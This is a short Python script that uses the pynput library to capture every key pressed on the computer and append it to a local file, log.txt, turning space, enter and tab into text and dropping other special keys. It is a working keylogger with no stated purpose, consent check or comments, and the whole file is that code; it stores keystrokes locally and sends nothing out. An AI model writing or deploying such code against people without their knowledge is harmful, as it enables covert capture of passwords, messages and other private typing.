from pynput.keyboard import Listener

def writetoFile(key):
    letter = str(key)
    letter = letter.replace("'", "")

    if letter == "Key.space":
        letter = " "
    elif letter == "Key.enter":
        letter = "\n"
    elif letter == "Key.tab":
        letter = "\t"
    elif letter == "Key.backspace":
        letter = ""
    elif letter == "Key.shift":
        letter = ""
    elif letter == "Key.ctrl_l" or letter == "Key.ctrl_r":
        letter = ""
    elif letter == "Key.alt_l" or letter == "Key.alt_r":
        letter = ""
    elif letter == "Key.caps_lock":
        letter = ""
    elif letter == "Key.esc":
        letter = ""
    elif letter == "Key.delete":
        letter = ""

    with open("log.txt", "a") as f:
        f.write(letter)

with Listener(on_press= writetoFile) as l:
    l.join()
